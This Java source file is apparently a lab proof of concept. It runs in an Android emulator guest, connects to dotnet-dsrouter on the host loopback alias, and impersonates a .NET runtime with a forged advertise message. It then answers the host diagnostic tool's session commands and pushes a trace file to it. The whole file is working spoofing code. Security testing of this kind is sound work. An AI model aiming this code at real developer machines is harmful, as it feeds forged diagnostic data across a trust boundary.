import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.Socket;

/**
 * Inert Android-emulator guest attacker for the V5-E013 dsrouter lab.
 * Runs inside the Android emulator (no host UID) and connects to the
 * default Android-emulator host-loopback alias 10.0.2.2:9000, where
 * dotnet-dsrouter android-emu listens by default.
 *
 * It advertises itself as the .NET runtime and serves the paired host
 * diagnostic tool's Start / ResumeRuntime / Stop commands. The trace
 * bytes are synthetic lab data pushed with the harness.
 */
public class Attacker {
    private static final byte[] IPC_MAGIC = ascii("DOTNET_IPC_V1\0");
    private static final byte[] ADVR_MAGIC = ascii("ADVR_V1\0");

    private static byte[] ascii(String s) {
        try {
            return s.getBytes("US-ASCII");
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }

    private static byte[] readN(InputStream in, int n) throws IOException {
        byte[] b = new byte[n];
        int off = 0;
        while (off < n) {
            int r = in.read(b, off, n - off);
            if (r < 0) break;
            off += r;
        }
        if (off == n) return b;
        byte[] out = new byte[off];
        System.arraycopy(b, 0, out, 0, off);
        return out;
    }

    private static void sendAdvertise(Socket s) throws IOException {
        byte[] msg = new byte[34];
        System.arraycopy(ADVR_MAGIC, 0, msg, 0, ADVR_MAGIC.length);
        for (int i = 0; i < 16; i++) msg[8 + i] = 0x41;
        long pid = 424242L;
        for (int i = 0; i < 8; i++) msg[24 + i] = (byte) ((pid >> (8 * i)) & 0xff);
        msg[32] = 0;
        msg[33] = 0;
        s.getOutputStream().write(msg);
        s.getOutputStream().flush();
    }

    private static void sendOk(OutputStream out, boolean withSession, long session) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(IPC_MAGIC);
        int size = withSession ? 28 : 20;
        bos.write(size & 0xff);
        bos.write((size >> 8) & 0xff);
        bos.write(0xff); // Server
        bos.write(0x00); // OK
        bos.write(0);
        bos.write(0);
        if (withSession) {
            for (int i = 0; i < 8; i++) bos.write((byte) ((session >> (8 * i)) & 0xff));
        }
        out.write(bos.toByteArray());
        out.flush();
    }

    private static Socket connect() throws IOException {
        Socket s = new Socket();
        s.setTcpNoDelay(true);
        s.setSoTimeout(30000);
        s.connect(new java.net.InetSocketAddress("10.0.2.2", 9000), 10000);
        return s;
    }

    private static int[] readCommand(InputStream in, byte[][] payloadOut) throws IOException {
        byte[] hdr = readN(in, 20);
        if (hdr.length != 20) return null;
        int size = (hdr[14] & 0xff) | ((hdr[15] & 0xff) << 8);
        int cmdset = hdr[16] & 0xff;
        int cmdid = hdr[17] & 0xff;
        byte[] payload = size > 20 ? readN(in, size - 20) : new byte[0];
        if (payloadOut != null) payloadOut[0] = payload;
        return new int[] {cmdset, cmdid, size};
    }

    private static String cmd(int[] c) {
        if (c == null) return "null";
        return "(" + c[0] + "," + c[1] + "," + c[2] + ")";
    }

    private static String uidText() {
        try {
            FileInputStream in = new FileInputStream("/proc/self/status");
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int r;
            while ((r = in.read(buf)) > 0) bos.write(buf, 0, r);
            in.close();
            String s = new String(bos.toByteArray(), "US-ASCII");
            for (String line : s.split("\\n")) {
                if (line.startsWith("Uid:")) return line.trim();
            }
        } catch (Exception e) {
            return "uid_unknown";
        }
        return "uid_unknown";
    }

    public static void main(String[] args) {
        try {
            System.out.println("ANDROID_ATTACKER uid_line=" + uidText() + " user=" + System.getProperty("user.name"));
            String tracePath = args.length > 0 ? args[0] : System.getProperty("v5.trace", "/data/local/tmp/trace-map.nettrace");
            byte[] trace = readAll(tracePath);
            System.out.println("ANDROID_ATTACKER trace=" + tracePath + " bytes=" + trace.length);

            Socket s1 = connect();
            sendAdvertise(s1);
            System.out.println("ADVERTISED1");
            byte[][] p1 = new byte[1][];
            int[] c1 = readCommand(s1.getInputStream(), p1);
            System.out.println("CMD1 cmd=" + cmd(c1) + " payload=" + p1[0].length);
            if (c1 != null && c1[0] == 0x02 && c1[1] >= 0x02) {
                sendOk(s1.getOutputStream(), true, 0x1234567890ABCDEFL);
                s1.getOutputStream().write(trace);
                s1.getOutputStream().flush();
                System.out.println("SENT_START_OK_AND_TRACE");
            } else {
                sendOk(s1.getOutputStream(), false, 0);
                System.out.println("SENT_OK_NONSTART");
            }

            Socket s2 = connect();
            sendAdvertise(s2);
            System.out.println("ADVERTISED2");
            byte[][] p2 = new byte[1][];
            int[] c2 = readCommand(s2.getInputStream(), p2);
            System.out.println("CMD2 cmd=" + cmd(c2) + " payload=" + p2[0].length);
            if (c2 != null) sendOk(s2.getOutputStream(), false, 0);
            if (c2 != null && c2[0] == 0x04 && c2[1] == 0x01) {
                Thread.sleep(100);
                s2.close();
                Socket s3 = connect();
                sendAdvertise(s3);
                System.out.println("ADVERTISED3");
                byte[][] p3 = new byte[1][];
                int[] c3 = readCommand(s3.getInputStream(), p3);
                System.out.println("CMD3 cmd=" + cmd(c3) + " payload=" + p3[0].length);
                if (c3 != null) sendOk(s3.getOutputStream(), false, 0);
                Thread.sleep(600);
                s3.close();
            } else {
                Thread.sleep(600);
                s2.close();
            }
            Thread.sleep(1200);
            s1.close();
            System.out.println("ANDROID_ATTACKER_DONE");
        } catch (Throwable t) {
            System.out.println("ANDROID_ATTACKER_ERROR " + t);
            t.printStackTrace(System.out);
        }
    }

    private static byte[] readAll(String path) throws IOException {
        File f = new File(path);
        FileInputStream in = new FileInputStream(f);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int r;
        while ((r = in.read(buf)) > 0) bos.write(buf, 0, r);
        in.close();
        return bos.toByteArray();
    }
}
